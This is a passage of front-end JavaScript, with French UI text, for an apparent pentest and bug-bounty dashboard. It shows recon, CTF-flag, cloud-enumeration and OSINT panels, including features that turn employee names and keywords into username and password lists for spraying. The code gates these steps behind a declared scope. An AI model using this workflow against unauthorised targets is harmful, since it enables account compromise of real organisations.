            h("td", {}, h("button", { class: "ghost small", onclick: () => submissionDialog({}, x) }, "✎"),
              h("button", { class: "ghost small", onclick: () => del(x), title: "Retirer" }, "🗑")));
        }))
        : h("p", { class: "muted small" }, "Aucun rapport suivi sur ce programme. Le bouton « 📌 Suivre ce rapport » du brouillon de rapport l'ajoute ici, ou ajoute-le à la main."),
      h("div", { class: "row left" }, h("button", { class: "ghost small", onclick: () => submissionDialog() }, "+ Ajouter un rapport"))].filter(Boolean));
  }).catch((e) => box.replaceChildren(h("h3", {}, "📌 Mes rapports"), h("p", { class: "error" }, e.message)));
  return box;
}

function bountyMap(d) {
  const live = S.state.findings.filter((f) => f.source === "httpx");
  const leads = S.state.findings.filter((f) => f.source === "urls" || f.source === "arjun");
  const vulns = S.state.findings.filter((f) => f.source === "nuclei" && f.severity !== "info");
  return h("div", { class: "panel" }, h("h3", {}, "Surface d'attaque"),
    live.length ? h("table", {}, h("tr", {}, ["Statut", "Site", "Titre, serveur, technos"].map((x) => h("th", {}, x))),
      live.slice(0, 60).map((f) => h("tr", {}, h("td", { class: f.status ? `st-${String(f.status)[0]}` : "" }, f.status ?? ""),
        h("td", {}, h("a", { href: f.url, target: "_blank", rel: "noreferrer" }, f.url)), h("td", { class: "detail" }, f.detail))))
      : h("p", { class: "muted" }, d.bounty.subdomains ? "Sous-domaines trouvés : lance httpx pour voir lesquels répondent."
        : "Aucun site pour l'instant. Lance la Recon bug bounty."),
    leads.length || vulns.length ? h("p", { class: "small" },
      vulns.length ? `${vulns.length} résultat(s) nuclei à vérifier à la main. ` : "",
      leads.length ? `${leads.length} piste(s) dans les URLs et paramètres. ` : "",
      h("a", { href: "#", onclick: (e) => { e.preventDefault(); goTab(vulns.length ? "exploits" : "recon"); } }, "Voir")) : null);
}

function renderDashboard(d) {
  const c = d.counts;
  const tile = (n, label, cls = "", onclick = null) =>
    h("div", { class: `tile ${cls}` + (onclick ? " link" : ""), onclick }, h("b", {}, n), h("span", {}, label));
  const b = d.bounty;
  const tiles = b ? h("div", { class: "tiles" },
    tile(b.subdomains, "sous-domaines", "", () => goTab("workspace")),
    tile(b.live, "sites vivants", "", () => goTab("recon")),
    tile(S.state.endpoint_count || 0, "URLs collectées", "", () => goTab("workspace")),
    tile(b.leads, "pistes", b.leads ? "hot" : "", () => goTab("recon")),
    tile(b.nuclei_high, "nuclei high/critical", b.nuclei_high ? "hot" : "", () => goTab("exploits")),
    tile(b.idor + b.verified, "IDOR et pistes confirmées", b.idor + b.verified ? "hot" : "", () => goTab("enum")),
    tile(b.takeover_high, "prises de contrôle probables", b.takeover_high ? "hot" : "", () => goTab("recon")),
    tile(b.js_secrets, `secrets JS${b.js_files ? ` (${b.js_files} fichiers .js)` : ""}`, b.js_secrets ? "hot" : "", () => goTab("enum")),
    tile(newsTotal(b), "nouveautés", newsTotal(b) && b.seen_ts ? "win" : "", () => document.getElementById("bb-news")?.scrollIntoView({ behavior: "smooth" }))) : h("div", { class: "tiles" },
    tile(c.hosts, c.hosts > 1 ? "hôtes" : "hôte"),
    tile(c.ports, "ports ouverts"),
    tile(c.urls, "URLs web", "", () => goTab("recon")),
    tile(c.cves, "CVE fiables", c.cves ? "hot" : "", () => goTab("exploits")),
    tile(c.confirmed, "confirmées", c.confirmed ? "win" : "", () => goTab("exploits")),
    tile(c.creds, c.creds_valid ? `identifiants (${c.creds_valid} valides)` : "identifiants", c.creds_valid ? "win" : "", () => goTab("creds")),
    tile(c.jobs, "jobs lancés"));

  const steps = h("div", { class: "phases" }, d.phases.map((p, i) =>
    h("div", { class: `phase-step ${STATUS_CLASS[p.status] || ""}`, onclick: () => goTab(p.id), title: p.tools.join(", ") },
      h("div", { class: "phase-num" }, p.status === "fait" ? "✓" : String(i + 1)),
      h("div", {}, h("strong", {}, p.label), h("div", { class: "small" }, p.status),
        p.tools.length ? h("div", { class: "muted small" }, p.tools.slice(0, 3).join(", ") + (p.tools.length > 3 ? "…" : "")) : null))));

  const actions = d.actions.length
    ? h("ul", { class: "actions" }, d.actions.map((a) => h("li", {},
        h("div", { class: "grow" }, h("strong", {}, a.label), h("div", { class: "muted small" }, a.why)),
        h("button", { class: "small", onclick: () => doAction(a), disabled: a.kind === "playbook" && d.busy }, "Go"))))
    : h("p", { class: "muted" }, "Rien d'évident à faire : regarde les résultats et tes notes.");

  const cats = Object.fromEntries(d.categories.map((x) => [x.id, x.label]));
  const hosts = d.hosts.length ? d.hosts.map((host) => {
    const groups = {};
    for (const p of host.ports) (groups[p.category] ||= []).push(p);
    return h("div", { class: "host" },
      h("div", { class: "host-head" }, h("strong", {}, host.host),
        host.host === d.target && d.domain ? h("span", { class: "muted" }, ` · ${d.domain}`) : null,
        h("span", { class: "muted small" }, ` · ${host.ports.length} port(s)`)),
      h("div", { class: "cat-grid" }, d.categories.filter((x) => groups[x.id]).map((cat) =>
        h("div", { class: `cat cat-${cat.id}` }, h("div", { class: "cat-title" }, cats[cat.id]),
          groups[cat.id].map((p) => h("div", { class: "port" + (p.cves.some((x) => x.confidence === "confirmé") ? " pwned" : p.cves.length ? " vuln" : "") },
            h("div", { class: "port-head" }, h("b", {}, `${p.port}`), h("span", { class: "muted small" }, `/${p.protocol} ${p.name}`)),
            p.product ? h("div", { class: "small" }, `${p.product} ${p.version}`.trim()) : null,
            p.urls.length ? h("a", { href: p.urls[0], target: "_blank", rel: "noreferrer", class: "small" }, p.urls[0]) : null,
            p.cves.length || p.cves_verify ? h("div", { class: "port-cves" }, p.cves.map((x) =>
              h("a", { href: x.url, target: "_blank", rel: "noreferrer", class: `conf ${CONF_CLASS[x.confidence]}`,
                title: x.kev ? "Exploitée dans la nature (CISA KEV)" : "" }, x.cve + (x.kev ? " 🔥" : ""))),
              p.cves_verify ? h("span", { class: "muted small" }, `+${p.cves_verify} à vérifier`) : null) : null))))));
  }) : [h("p", { class: "muted" }, "Aucun service découvert. Lance la Recon complète pour remplir la carte.")];

  const hasEntry = !b && (S.state.findings || []).some((f) => f.source === "cve" || f.source === "searchsploit");
  const footIn = !b && (hasEntry || (S.state.journal || []).some((e) => ["foothold", "privesc", "flag"].includes(e.kind) || (S.jobs || []).some((j) => j.connected)));
  return [b ? bountyBar(d) : autopilotBar(d), tiles,
    !b ? flagsPanel() : null,
    h("div", { class: "dash-row" },
      h("div", { class: "panel grow" }, h("h3", {}, "Avancement"), steps),
      h("div", { class: "panel next" }, h("h3", {}, "Prochaines actions"), actions)),
    questsOn() && (footIn || (S.state.services || []).length || (S.state.findings || []).length) ? questsBlock() : null,
    b ? newsPanel(d) : null,
    b && !d.hosts.length ? bountyMap(d) : h("div", { class: "panel" }, h("h3", {}, "Carte de la cible"), ...hosts),
    b && d.hosts.length ? bountyMap(d) : null,
    b ? capturesPanel(d) : null,
    b ? submissionsPanel() : null].filter(Boolean);
}

function flagsPanel() {
  const flags = (S.state.journal || []).filter((e) => e.kind === "flag");
  const addFlag = async () => {
    const label = prompt("Nom du flag (ex : user.txt ou root.txt)", flags.length ? "root.txt" : "user.txt");
    if (!label) return;
    const val = prompt("Valeur du flag", "");
    if (val === null) return;
    try {
      await api(`/api/workspaces/${S.ws}/journal`, {
        method: "POST",
        body: { kind: "flag", text: label.trim(), detail: val.trim(), phase: /root|admin|system|proof/i.test(label) ? "post" : "access" },
      });
      toast("Flag enregistré dans le journal");
      await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" },
    h("div", { class: "row" },
      h("h3", { class: "grow" }, `🏁 Flags (${flags.length})`),
      h("button", { class: "ghost small", onclick: addFlag }, "+ Enregistrer un flag")),
    flags.length
      ? h("div", { class: "row left" }, flags.map((f) => h("span", { class: "badge", title: f.detail || f.text },
          `${f.text}${f.detail ? " · " + f.detail.slice(0, 18) + (f.detail.length > 18 ? "…" : "") : ""}`,
          f.detail ? h("button", { class: "ghost small", onclick: () => copy(f.detail), title: "Copier le flag" }, "⧉") : null)))
      : h("p", { class: "muted small" }, "Aucun flag enregistré. Les flags lus dans un shell (user.txt, root.txt, HTB{…}) sont détectés automatiquement dans la console."));
}

// ── Playbooks ─────────────────────────────────────────────────────────────────
const running = () => S.runs.find((r) => r.status === "running");

function stepLabel(st) {
  let extra = "";
  if (st.for_each === "url") extra = " ×URL";
  if (st.for_each === "service") extra = " ×service";
  if (st.when.includes("domain")) extra += " (si domaine)";
  if (st.when.includes("user")) extra += " (avec identifiant)";
  if (st.options) extra += ` [${st.options.join(", ")}]`;
  if (st.when_port.length) extra += ` (si ${st.when_port.join("/")})`;
  return st.name + extra;
}

function playbookCard(pb) {
  const busy = !!running(), off = pb.steps.filter((st) => !st.installed).length;
  return h("div", { class: "card pb" },
    h("div", { class: "card-head" }, h("strong", {}, pb.name),
      pb.custom ? h("span", { class: "badge mine" }, "perso") : null),
    h("p", { class: "muted small" }, pb.help),
    fold(`etapes-${pb.id}`, `${pb.steps.length} étape(s)${off ? `, dont ${off} sautée(s) : outil absent` : ""}`,
      () => h("div", { class: "steps" }, pb.steps.map((st) =>
        h("span", { class: "step" + (st.installed ? "" : " off"), title: st.installed ? "" : "non installé : étape sautée" }, stepLabel(st)))),
      { session: true }),
    h("button", { onclick: () => startPlaybook(pb), disabled: busy }, busy ? "Un playbook tourne déjà" : "Lancer le playbook"));
}

async function startPlaybook(pb) {
  const st = S.state;
  const skipped = pb.steps.filter((x) => !x.installed).map((x) => x.name);
  const msg = `Lancer « ${pb.name} » sur ${st.target}${st.domain ? " / " + st.domain : ""} ?\n\n` +
    pb.steps.map((x, i) => `${i + 1}. ${stepLabel(x)}${x.installed ? "" : "  (sauté : non installé)"}`).join("\n");
  if (!confirm(msg)) return;
  try {
    const run = await api(`/api/workspaces/${S.ws}/playbooks/${pb.id}`, { method: "POST" });
    upsertRun(run); render();
    if (skipped.length) toast(`Sautés (non installés) : ${skipped.join(", ")}`);
  } catch (e) { toast(e.message, true); }
}

function upsertRun(run) {
  const i = S.runs.findIndex((r) => r.id === run.id);
  if (i >= 0) S.runs[i] = run; else S.runs.unshift(run);
  renderRun();
}

function renderRun() {
  const box = $("#pb-run");
  const run = running() || S.runs[0];
  if (!run) { box.hidden = true; return; }
  const pb = S.reg.playbooks.find((p) => p.id === run.playbook);
  box.hidden = false;
  const label = { running: "en cours", done: "terminé", cancelled: "arrêté", failed: "échec" }[run.status] || run.status;
  box.replaceChildren(...[
    h("h3", {}, h("span", {}, `${run.playbook === "auto" ? "🚀" : "Playbook :"} ${run.name} · ${label}`),
      run.report ? h("button", { class: "small", onclick: () => showReport(run.report) }, "📄 Voir le rapport") : null,
      run.status === "running"
        ? h("button", { class: "danger small", onclick: () => api(`/api/playbooks/runs/${run.id}`, { method: "DELETE" }) }, "Arrêter")
        : h("button", { class: "ghost small", onclick: () => { box.hidden = true; } }, "Masquer")),
    pb ? h("div", { class: "steps" }, pb.steps.map((st, i) => h("span", { class: "step" +
      (i < run.current || run.status === "done" ? " ok" : i === run.current && run.status === "running" ? " cur" : "") +
      (st.installed ? "" : " off") }, st.name))) : null,
    h("ul", {}, run.log.slice().reverse().map((l) => h("li", {}, l))),
  ].filter(Boolean));
}

// ── Cloud ─────────────────────────────────────────────────────────────────────
const ACCESS_HELP = {
  anon: "Ne demande aucun compte : seulement des informations publiques. Disponible aussi en bug bounty.",
  aws: "Utilise un profil AWS (aws configure --profile …). « Qui suis-je (AWS) » doit d'abord confirmer que son compte est dans le scope.",
  azure: "Se connecte avec un compte Entra ID (utilisateur et mot de passe de l'onglet Identifiants). Le tenant doit être dans le scope.",
  azcli: "Utilise ta session « az login ». « Qui suis-je (Azure) » doit d'abord confirmer que son tenant est dans le scope.",
  token: "Réutilise le jeton obtenu par « ROADrecon : connexion » (rangé dans le workspace).",
};
const CLOUD_KIND = { account: "compte AWS", tenant: "tenant", domain: "domaine", keyword: "mot-clé" };

// Mêmes valeurs par défaut que le serveur (cloud_defaults) : tirées du scope cloud et des découvertes
function cloudKind(e) {
  if (/^\d{12}$/.test(e)) return "account";
  if (/^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/.test(e)) return "tenant";
  if (/^([a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$/.test(e)) return "domain";
  return "keyword";
}
function cloudKeywords(st) {
  const out = new Set();
  for (const e of st.cloud_scope || []) {
    const k = cloudKind(e);
    if (k === "keyword") out.add(e);
    else if (k === "domain" && e.split(".")[0].length >= 3) out.add(e.split(".")[0]);
  }
  return [...out].sort();
}
function cloudDefault(v, st) {
  const scope = st.cloud_scope || [];
  const kws = cloudKeywords(st);
  if (v === "cloud_domain") return scope.find((e) => cloudKind(e) === "domain") || st.domain || "";
  if (v === "cloud_keyword") return kws[0] || "";
  if (v === "cloud_tenant") {
    const t = (st.cloud_tenants || []).find((x) => x.tenant_id && (scope.includes(x.tenant_id) || scope.includes(x.domain)));
    return t ? t.tenant_id : scope.find((e) => ["tenant", "domain"].includes(cloudKind(e))) || "";
  }
  if (v === "bucket") {
    const a = (st.cloud_assets || []).find((x) => x.platform === "aws" && x.name && kws.some((k) => x.name.includes(k)));
    return a ? a.name : "";
  }
  if (v === "pacu_session") return `chocoscan-${S.ws}`.replace(/[^A-Za-z0-9_.-]/g, "-").slice(0, 40);
  return "";
}

function cloudBlock() {
  const box = h("div");
  (async () => {
    let c;
    try { c = await api(`/api/workspaces/${S.ws}/cloud`); } catch (e) { box.replaceChildren(h("p", { class: "muted" }, e.message)); return; }
    if (!box.isConnected) return;                // onglet ou cible changés entre-temps
    const bounty = S.state.mode === "bounty";
    box.replaceChildren(...[cloudScopePanel(c), bounty ? null : cloudIdentityPanel(c), cloudTenantsPanel(c), cloudAssetsPanel(c),
      bounty ? null : cloudReportsPanel(c), findingsBlock(["prowler", "cloud"])].filter(Boolean));
  })();
  return box;
}

function cloudScopePanel(c) {
  const ta = h("textarea", { rows: 3, placeholder: "123456789012\ncontoso.com\ncontoso" });
  ta.value = (c.scope || []).join("\n");
  const save = async () => {
    try {
      await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { cloud_scope: ta.value.split("\n").map((x) => x.trim()).filter(Boolean) } });
      await refreshState(); toast("Scope cloud enregistré"); render();
    } catch (e) { toast(e.message, true); }
  };
  const chips = (c.scope || []).map((e) => h("span", { class: "badge" }, `${CLOUD_KIND[c.kinds[e]] || "?"} : ${e}`));
  return h("div", { class: "panel" }, h("h3", {}, "Scope cloud"),
    h("p", { class: "muted small" }, "Une entrée par ligne, seulement ce que la mission autorise : ID de compte AWS (12 chiffres), ID de tenant Entra ID, domaine (contoso.com), mot-clé des buckets (contoso). Un domaine vaut aussi mot-clé (contoso.com → contoso)."),
    ta, chips.length ? h("div", { class: "row left wrap" }, ...chips) : null,
    h("div", { class: "row" }, h("button", { class: "small", onclick: save }, "Enregistrer le scope")));
}

function cloudIdentityPanel(c) {
  const rows = (c.identities || []).map((i) => h("tr", {},
    h("td", {}, i.provider === "aws" ? `AWS · profil ${i.profile}` : "Azure · az login"),
    h("td", {}, h("code", {}, i.provider === "aws" ? i.account : i.tenant)),
    h("td", { class: "small" }, i.provider === "aws" ? i.arn : `${i.user || "?"} · ${i.subscription_name || i.subscription || ""}`),
    h("td", {}, i.ok ? h("span", { class: "badge ok" }, "dans le scope") : h("span", { class: "badge noisy", title: i.why }, "bloqué"))));
  const keys = S.state.creds.filter((x) => x.kind === "clé AWS");
  return h("div", { class: "panel" }, h("h3", {}, "Qui suis-je"),
    rows.length
      ? h("table", {}, h("thead", {}, h("tr", {}, ...["Session", "Compte / tenant", "Identité", ""].map((x) => h("th", {}, x)))), h("tbody", {}, rows))
      : h("p", { class: "muted small" }, "Pas encore vérifié. Les outils 🔑 Profil AWS et 🔑 Session az login refusent de partir tant que « Qui suis-je » n'a pas confirmé un compte du scope (vérification valable 12 h)."),
    h("div", { class: "row left" },
      h("button", { class: "small", onclick: () => wifiRun("aws-whoami") }, "Qui suis-je (AWS)"),
      h("button", { class: "small ghost", onclick: () => wifiRun("az-whoami") }, "Qui suis-je (Azure)")),
    keys.length ? h("p", { class: "hint small" }, `${keys.length} clé(s) AWS trouvée(s) dans Identifiants (${keys.map((k) => k.user).join(", ")}). `,
      "Avec sa clé secrète : aws configure --profile client, puis « Qui suis-je (AWS) » avec ce profil.") : null);
}

function cloudTenantsPanel(c) {
  if (!(c.tenants || []).length)
    return h("div", { class: "panel" }, h("h3", {}, "Tenants Microsoft 365"),
      h("p", { class: "muted small" }, "Lance « Tenant Microsoft 365 (cloud-recon) » sur le domaine du client : ID du tenant, authentification gérée ou fédérée (ADFS)."));
  return h("div", { class: "panel" }, h("h3", {}, "Tenants Microsoft 365"),
    h("table", {}, h("thead", {}, h("tr", {}, ...["Domaine", "M365", "Authentification", "ID du tenant", "Région", ""].map((x) => h("th", {}, x)))),
      h("tbody", {}, c.tenants.map((t) => h("tr", {},
        h("td", {}, t.domain), h("td", {}, t.m365 ? "oui" : "non"),
        h("td", {}, t.namespace === "Federated" ? h("span", { title: t.auth_url }, `fédérée (${t.brand || "IdP"})`) : t.namespace === "Managed" ? "Entra ID" : "—"),
        h("td", {}, t.tenant_id ? h("code", {}, t.tenant_id) : "—"), h("td", {}, t.region || "—"),
        h("td", {}, t.in_scope && t.tenant_id && S.state.mode !== "bounty"
          ? h("button", { class: "small ghost", onclick: () => wifiRun("roadrecon-device", { cloud_tenant: t.tenant_id }) }, "ROADrecon")
          : t.in_scope ? "" : h("span", { class: "muted small", title: "Ajoute le domaine ou l'ID du tenant au scope cloud" }, "hors scope")))))));
}

function cloudAssetsPanel(c) {
  const assets = c.assets || [];
  if (!assets.length)
    return h("div", { class: "panel" }, h("h3", {}, "Buckets et stockages"),
      h("p", { class: "muted small" }, "Lance « Buckets et stockages publics (cloud_enum) » avec un mot-clé du scope."));
  const label = { public: "OUVERT", protected: "protégé", disabled: "désactivé" };
  return h("div", { class: "panel" }, h("h3", {}, `Buckets et stockages (${assets.length})`),
    h("table", {}, h("thead", {}, h("tr", {}, ...["Nom", "Type", "Accès", "URL", ""].map((x) => h("th", {}, x)))),
      h("tbody", {}, assets.map((a) => h("tr", {},
        h("td", {}, h("code", {}, a.name)), h("td", { class: "small" }, `${a.platform} · ${a.kind}`),
        h("td", {}, h("span", { class: a.access === "public" ? "badge noisy" : "badge" }, label[a.access] || a.access)),
        h("td", { class: "small" }, a.url),
        h("td", {}, a.platform === "aws" && a.access === "public" && a.in_scope
          ? h("button", { class: "small", onclick: () => wifiRun("s3-anon", { bucket: a.name }) }, "Lister")
          : a.in_scope ? "" : h("span", { class: "muted small" }, "hors scope")))))),
    h("p", { class: "muted small" }, "Un nom qui contient le mot-clé n'appartient pas forcément au client : vérifie (contenu, tags, DNS) avant d'aller plus loin."));
}

async function cloudDownload(file) {
  try {
    const r = await fetch(`/api/workspaces/${S.ws}/cloud/file?file=${encodeURIComponent(file)}`, { headers: { "X-Token": TOKEN } });
    if (!r.ok) throw new Error((await r.json().catch(() => ({}))).detail || r.statusText);
    triggerBlobDownload(await r.blob(), file);
  } catch (e) { toast(e.message, true); }
}

function cloudReportsPanel(c) {
  const p = c.prowler || {};
  const sev = Object.entries(p).map(([k, n]) => h("span", { class: `badge sev-${k}` }, `${n} ${k}`));
  const files = [...(c.reports || []).map((f) => ({ ...f, what: "Rapport Prowler" })),
    ...(c.exports || []).map((f) => ({ ...f, what: "Export AzureHound (à importer dans BloodHound CE)" }))];
  return h("div", { class: "panel" }, h("h3", {}, "Rapports et exports"),
    sev.length ? h("div", { class: "row left" }, h("span", {}, "Prowler :"), ...sev) : null,
    files.length
      ? files.map((f) => h("div", { class: "row" }, h("span", { class: "grow" }, `${f.what} · `, h("code", {}, f.file)),
          h("button", { class: "small ghost", onclick: () => cloudDownload(f.file) }, "Télécharger")))
      : h("p", { class: "muted small" }, "Les rapports HTML de Prowler et les exports d'AzureHound apparaîtront ici."),
    c.roadrecon_token || c.roadrecon_db ? h("p", { class: "small" }, "ROADrecon : ",
      c.roadrecon_token ? "jeton obtenu" : "", c.roadrecon_token && c.roadrecon_db ? ", " : "",
      c.roadrecon_db ? "base roadrecon.db prête (« ROADrecon : interface web »)" : "") : null);
}

// ── OSINT ─────────────────────────────────────────────────────────────────────
function osintBlock() {
  const box = h("div");
  (async () => {
    let o;
    try { o = await api(`/api/workspaces/${S.ws}/osint`); } catch (e) { box.replaceChildren(h("p", { class: "muted" }, e.message)); return; }
    if (!box.isConnected) return;                // onglet ou cible changés entre-temps
    S.osintDefaults = o.defaults || {};
    box.replaceChildren(osintScopePanel(o), osintEmailsPanel(o), osintUsersPanel(o), osintPasswordsPanel(o), osintInfraPanel(o), osintMetaPanel(o),
      osintMailPanel(o), osintDorksPanel(o), osintSitesPanel(o), findingsBlock(["osint"]));
  })();
  return box;
}

function osintScopePanel(o) {
  const ta = h("textarea", { rows: 3, placeholder: "contoso.com\ngithub.com/contoso" });
  ta.value = (o.scope || []).join("\n");
  const save = async () => {
    try {
      await api(`/api/workspaces/${S.ws}`, { method: "PATCH", body: { osint_scope: ta.value.split("\n").map((x) => x.trim()).filter(Boolean) } });
      await refreshState(); toast("Scope OSINT enregistré"); render();
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" }, h("h3", {}, "Scope OSINT"),
    h("p", { class: "muted small" }, "Les domaines de l'organisation et son organisation GitHub, un par ligne. Le domaine de la cible compte déjà. On ne cherche que l'organisation et ses adresses professionnelles, jamais les comptes personnels de quelqu'un."),
    ta, h("div", { class: "row" }, h("button", { class: "small", onclick: save }, "Enregistrer le scope")));
}

function osintEmailsPanel(o) {
  const emails = (o.emails || []).filter((e) => e.in_scope);
  const fmt = o.format && o.format.format;
  const addFromEmails = async () => {
    try {
      const r = await api(`/api/workspaces/${S.ws}/osint/users`, { method: "POST", body: { from_emails: true } });
      await refreshState(); toast(`${r.added} utilisateur(s) ajouté(s) à la liste`); render();
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" }, h("h3", {}, `Adresses de l'organisation (${emails.length})`),
    emails.length
      ? h("div", {},
          fmt ? h("p", {}, "Format probable : ", h("strong", {}, fmt), ` (ex : ${o.format.example}), ${Math.round(o.format.share * 100)} % des adresses.`) : null,
          h("div", { class: "row left wrap" }, ...emails.slice(0, 60).map((e) => h("span", { class: "badge" }, e.email)),
            emails.length > 60 ? h("span", { class: "muted small" }, `… et ${emails.length - 60} autre(s)`) : null),
          h("div", { class: "row left" },
            h("button", { class: "small", disabled: !o.people_new, onclick: addFromEmails },
              o.people_new ? `Ajouter ${o.people_new} identifiant(s) à la liste d'utilisateurs` : "Identifiants déjà dans la liste"),
            S.state.mode === "bounty" ? null : h("button", { class: "small ghost", onclick: () => wifiRun("osint-holehe", { email: (emails.find((e) => e.person) || emails[0]).email }) }, "holehe sur une adresse")))
      : h("p", { class: "muted small" }, "Lance « Adresses et sous-domaines (theHarvester) » : les adresses du domaine arrivent ici, les sous-domaines dans Recon."));
}

function osintUsersPanel(o) {
  const ta = h("textarea", { rows: 4, placeholder: "Jean Dupont\nMarie-Claire Martin\nDURAND Paul" });
  const sel = h("select", {}, ...Object.entries(o.formats || {}).map(([k, ex]) =>
    h("option", { value: k, selected: o.format && o.format.format === k }, `${k} (${ex})`)));
  const go = async () => {
    const names = ta.value.split("\n").map((x) => x.trim()).filter(Boolean);
    if (!names.length) return toast("Colle au moins un « Prénom Nom »", true);
    try {
      const r = await api(`/api/workspaces/${S.ws}/osint/users`, { method: "POST", body: { names, format: sel.value } });
      await refreshState(); toast(`${r.added} identifiant(s) ajouté(s) (${r.sample.join(", ")}…)`); ta.value = "";
    } catch (e) { toast(e.message, true); }
  };
  const found = o.names || [];
  const fill = () => { ta.value = found.map((n) => n.name).join("\n"); };
  return h("div", { class: "panel" }, h("h3", {}, "Noms → identifiants"),
    found.length ? h("div", { class: "row left" },
      h("span", {}, `${found.length} nom(s) trouvé(s) (${[...new Set(found.map((n) => n.source))].join(", ")})`),
      h("button", { class: "small ghost", onclick: fill }, "Mettre ces noms dans la liste")) : null,
    h("p", { class: "muted small" }, "Colle les noms des employés trouvés (site, LinkedIn, organigramme), choisis le format : ChocoScan génère les identifiants (accents retirés) et les ajoute à la liste d'utilisateurs de l'onglet AD (kerbrute, AS-REP roasting, spraying)."),
    ta, h("div", { class: "row" }, h("label", {}, "Format ", sel), h("button", { class: "small", onclick: go }, "Générer et ajouter")));
}

function osintPasswordsPanel(o) {
  const kw = h("textarea", { rows: 2, placeholder: "nom de la box ou de la société, projet…" });
  kw.value = [S.state.name, S.state.domain].filter(Boolean).join("\n");
  const names = h("textarea", { rows: 3, placeholder: "Jean Dupont\nMarie-Claire Martin" });
  const found = o.names || [];
  const fill = () => { names.value = found.map((n) => n.name).join("\n"); };
  const go = async () => {
    const keywords = kw.value.split("\n").map((x) => x.trim()).filter(Boolean);
    const list = names.value.split("\n").map((x) => x.trim()).filter(Boolean);
    if (!keywords.length && !list.length) return toast("Donne au moins un mot-clé ou un nom", true);
    try {
      const r = await api(`/api/workspaces/${S.ws}/osint/passwords`, { method: "POST", body: { keywords, names: list } });
      await refreshState(); toast(`${r.added} mot(s) de passe généré(s) (${r.sample.slice(0, 3).join(", ")}…)`);
    } catch (e) { toast(e.message, true); }
  };
  return h("div", { class: "panel" }, h("h3", {}, "Mots-clés → mots de passe"),
    found.length ? h("div", { class: "row left" },
      h("button", { class: "small ghost", onclick: fill }, "Mettre les noms trouvés")) : null,
    h("p", { class: "muted small" }, "Nom de la box/société, projet, employés trouvés : ChocoScan en tire des mots de passe candidats (capitalisé, +123, +année…), proposés ensuite dans le sélecteur de wordlist des outils de spray (nxc, hydra). Une proposition, pas des identifiants confirmés."),
    h("label", {}, "Mots-clés", kw), h("label", {}, "Noms (optionnel)", names),
    h("div", { class: "row" }, h("button", { class: "small", onclick: go }, "Générer"),
      S.state.osint_password_count ? h("span", { class: "muted small" }, `${S.state.osint_password_count} déjà générés`) : null));
}

function flag(cc) {
  return /^[A-Z]{2}$/.test(cc || "") ? String.fromCodePoint(...[...cc].map((c) => 0x1F1A5 + c.charCodeAt(0))) : "";
}

const INFRA_KIND = { cdn: ["CDN", "warn", "Le vrai serveur est caché derrière : cherche son IP d'origine"],
  cloud: ["cloud", "", "Hébergé chez un fournisseur cloud : voir aussi l'onglet Cloud"],
  client: ["réseau du client", "ok", "Le bloc réseau porte le nom du client : ses propres serveurs"],
  fai: ["hébergeur / FAI", "", ""], "privé": ["privé", "", "Adresse interne ou VPN : pas de géolocalisation"] };

function osintInfraPanel(o) {
  const infra = o.infra || [];
  const run = h("button", { class: "small", onclick: () => wifiRun("osint-ip") }, infra.length ? "Relancer" : "Géolocaliser l'infrastructure");
  if (!infra.length)
    return h("div", { class: "panel" }, h("h3", {}, "Infrastructure et géolocalisation"),
      h("p", { class: "muted small" }, "Où sont les serveurs du client (pays, ville), chez qui (hébergeur, cloud, CDN ou son propre réseau), et quels ports Shodan y a déjà vus. Seulement les IP et domaines du scope."),
      h("div", { class: "row left" }, run));
  const kind = (k) => { const [label, cls, tip] = INFRA_KIND[k] || [k || "?", "", ""]; return h("span", { class: `badge ${cls}`, title: tip }, label); };
  const map = (x) => {
    const [lat, lon] = (x.loc || "").split(",");
    return lat && lon ? h("a", { href: `https://www.openstreetmap.org/?mlat=${encodeURIComponent(lat)}&mlon=${encodeURIComponent(lon)}#map=11/${encodeURIComponent(lat)}/${encodeURIComponent(lon)}`,
      target: "_blank", rel: "noreferrer", title: "Position approximative (ville du fournisseur)" }, "carte") : null;
  };
  return h("div", { class: "panel" }, h("h3", {}, `Infrastructure et géolocalisation (${infra.length} IP)`),
    h("div", { class: "row left wrap" }, ...(o.countries || []).map(([c, n]) => h("span", { class: "badge" }, `${flag(c)} ${c} : ${n}`)), run),
    h("table", {}, h("thead", {}, h("tr", {}, ...["IP", "Noms", "Lieu", "Fournisseur", "Shodan", ""].map((x) => h("th", {}, x)))),
      h("tbody", {}, infra.map((x) => h("tr", {},
        h("td", {}, h("code", {}, x.ip)),
        h("td", { class: "small" }, (x.names || []).join(", ")),
        h("td", {}, x.private ? "—" : `${flag(x.country)} ${[x.city, x.country].filter(Boolean).join(", ")}`),
        h("td", {}, kind(x.private ? "privé" : x.kind), " ", h("span", { class: "small" }, [x.provider || x.org, x.asn].filter(Boolean).join(" · ")),
          x.net_name ? h("div", { class: "muted small" }, `${x.net_name}${x.net_range ? " (" + x.net_range + ")" : ""}`) : null),
        h("td", { class: "small" }, (x.ports || []).join(", ") || "—",
          (x.vulns || []).length ? h("span", {}, " ", h("a", { href: `https://www.shodan.io/host/${encodeURIComponent(x.ip)}`, target: "_blank", rel: "noreferrer" },
            h("span", { class: "badge noisy" }, `${x.vulns.length} CVE`))) : null),
        h("td", {}, map(x)))))),
    h("p", { class: "muted small" }, "La géolocalisation d'une IP donne la ville du centre de données ou du fournisseur, pas une adresse précise."));
}

function osintMetaPanel(o) {
  const m = o.meta || {};
  const copy = () => copyText(o.docs_dir, "Chemin copié");
  const list = (label, items) => (items || []).length
    ? h("p", { class: "small" }, h("strong", {}, `${label} : `), items.slice(0, 25).join(", "), items.length > 25 ? ` … (+${items.length - 25})` : "") : null;
  return h("div", { class: "panel" }, h("h3", {}, "Métadonnées des documents publiés"),
    h("p", { class: "muted small" }, "Télécharge les PDF, documents Office et images publiés par le client (recherche « Documents publiés » plus bas) dans ce dossier, puis lis leurs métadonnées : noms et logins des auteurs, logiciels et versions, chemins internes, GPS."),
    h("div", { class: "row left" }, h("code", {}, o.docs_dir || ""), h("button", { class: "small ghost", onclick: copy }, "Copier"),
      h("button", { class: "small", onclick: () => wifiRun("osint-meta") }, "Lire les métadonnées")),
    m.files ? h("div", {},
